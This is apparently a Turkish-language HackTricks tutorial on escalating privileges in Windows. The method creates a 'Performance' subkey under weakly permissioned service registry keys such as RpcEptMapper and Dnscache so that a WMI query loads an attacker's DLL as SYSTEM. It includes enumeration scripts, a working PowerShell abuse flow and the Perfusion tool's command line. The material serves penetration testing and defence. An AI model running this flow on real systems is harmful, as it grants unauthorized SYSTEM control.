# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>Service Registry'de AppendData/AddSubdirectory İzni

{{#include ../../banners/hacktricks-training.md}}

**Orijinal gönderi:** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>Özet

Bir hizmet kayıt defteri anahtarında yalnızca **`Create Subkey`** / **`AppendData/AddSubdirectory`** izniniz varsa bu yine de ayrıcalık yükseltme için iyi bir ipucudur. Genellikle **`ImagePath`, `ServiceDll` veya mevcut diğer değerlerin üzerine doğrudan yazamazsınız** ; ancak yine de aşağıdaki konumlarda bir **`Performance`** alt anahtarı oluşturabilirsiniz:

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- Belirtecinizin **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** **`KEY_CREATE_SUB_KEY`** iznine sahip olduğu diğer tüm anahtarlar

İşin püf noktası, Windows'un eski **PerfLib V1** kayıt modelini hâlâ desteklemesidir. Bir hizmetin **`Performance`** alt anahtarı varsa Windows, bir performans sayacı veri istediğinde buradan bir DLL yükleyebilir.

Microsoft belgelerine göre asgari kayıt şu şekildedir:<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

Buradan çıkarılacak saldırı odaklı sonuç şu: **`CreateSubKey` yerine yalnızca `SetValue` izniniz var diye bir hizmet kayıt defteri bulgusunu göz ardı etmeyin**.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>Kod yürütmek için bunun neden yeterli olduğu

Bu hizmetlerde varsayılan olarak `Performance` alt anahtarı genellikle **bulunmaz** ; dolayısıyla ihtiyacınız olan temel izin **`KEY_CREATE_SUB_KEY`** iznidir. Anahtar oluşturulup içinde `Library`/`Open`/`Collect`/`Close` değerleri yer aldığında, herhangi bir **performans sayacı tüketicisi** DLL'nin yüklenmesini tetikleyebilir.<sup>[[3]](#references)</sup>

Dikkat edilmesi gereken birkaç ayrıntı:

- **`Library`** değeri bir **tam DLL yolunu** gösterebilir.
- DLL, **`OpenPerfData`**, **`CollectPerfData`** ve **`ClosePerfData`** işlevlerini dışa aktarmalı ve `ERROR_SUCCESS` döndürmelidir.
- Kod, **tüketicinin bağlamında** çalışır; **bu, mutlaka savunmasız hizmet sürecinde çalıştığı anlamına gelmez**.
- Klasik `RpcEptMapper` / `Dnscache` örneğinde, bir **WMI performans sorgusu** **`wmiprvse.exe`** sürecinin DLL'yi **`NT AUTHORITY\SYSTEM`** olarak yüklemesini sağlayabilir.

Bu nedenle bu izin gözden geçirme sırasında kolayca gözden kaçabilir: üst hizmet anahtarı "tam yazılabilir" değildir, ancak yine de istismar edilebilir.

## <span class="translation-source-anchor" id="quick-enumeration"></span>Hızlı numaralandırma

**AccessChk** ile elle kontrol:

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

Hizmet anahtarlarında **`CreateSubKey`** iznine sahip düşük ayrıcalıklı sorumluları aramak için PowerShell örneği:

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

Yararlı araçlar:

- **PrivescCheck**: `Get-ModifiableRegistryPath`, özellikle bu tür sorunları tespit etmek için oluşturulmuştur.<sup>[[3]](#references)</sup>
- **SharpUp**: `SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**: Eski, savunmasız hedeflerde DLL bırakma, `Performance` kaydı oluşturma, WMI tetikleyicisi, belirteç çoğaltma ve temizleme işlemlerini otomatikleştirir (örneğin: `Perfusion.exe -c cmd -i -k Dnscache`).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>Kötüye kullanım akışı

`Performance` alt anahtarını oluşturun ve gerekli değerleri ekleyin:<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

Ardından **yükseltilmiş ayrıcalıklara sahip** bir performans tüketicisini tetikleyin. Klasik bir örnek, `Win32_Perf*` sınıfları üzerinden yapılan bir WMI sorgusudur:<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

İşleyişe ilişkin notlar:

- **`perfmon.exe`** işlemini başlatmak, sayaç kaydının doğru olduğunu doğrulamak için yararlıdır; ancak bu genellikle DLL'yi yalnızca **kendi kullanıcı bağlamınızda** yükler.
- Gerçek bir LPE için **yükseltilmiş ayrıcalıklara sahip** bir tüketiciyi (örneğin **WMI**) tetikleyin.
- Kendi istismarınızı yazıyorsanız, `cmd.exe` dosyasını doğrudan DLL içinden başlatmak genellikle size **0. oturumda** bir kabuk verir. `Perfusion`, ayrıcalıklı belirteci saldırganın oturumunda askıya alınmış olarak oluşturulan bir işleme çoğaltarak bu sorunu çözer.<sup>[[4]](#references)</sup>
- DLL mimarisini hedef tüketiciyle eşleştirin (**x64 sistemlerde x64**).

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>Sürüm notları / son gelişmeler

Geçmişte yerleşik zayıf anahtarlar şunlardı:<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**: `RpcEptMapper` ve `Dnscache`
- **Windows 8 / Windows Sunucusu 2012**: `RpcEptMapper`

`Perfusion`, **Nisan 2021** güncellemelerinin güncellenmiş **Windows 8 / Windows Server 2012** sistemlerindeki kolay istismar yolunu kapattığını belirtiyor; oysa **Windows 7 / Windows Server 2008 R2** , **`Dnscache`** üzerinden istismar edilebilir durumda kaldı.<sup>[[4]](#references)</sup>

Bu yöntem **yalnızca geçmişte kalmış bir şey** değildir. **Ocak 2025'te** Microsoft, **`Network Configuration Operators`** üyelerinin **`Dnscache`** ve **`NetBT`** altında alt anahtarlar oluşturmasına olanak tanıyan, AD DS ile ilgili benzer bir sorunu yamaladı; aynı **performans sayacı DLL'si kaydı** fikri, desteklenen sistemlerde **SYSTEM** yetkisine ulaşmak için yeniden kullanılabilirdi.<sup>[[2]](#references)</sup>

Dolayısıyla günümüz için çıkarılacak ders genel niteliktedir: düşük ayrıcalıklı bir sorumlunun **`CreateSubKey`** izni **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** üzerinde varsa, bulguyu göz ardı etmeden önce **`Performance`** alt anahtarının yeterli olup olmadığını kontrol edin.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft Learn - Uygulamanın Performance Anahtarını Oluşturma](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP - Active Directory Etki Alanı Hizmetlerinde Ayrıcalık Yükseltme Güvenlik Açığı (CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n - Windows RpcEptMapper Hizmetindeki Güvenli Olmayan Kayıt Defteri İzinleriyle Ayrıcalık Yükseltme](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n - Perfusion (RpcEptMapper kayıt defteri anahtarı izinleri güvenlik açığı için istismar aracı)](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
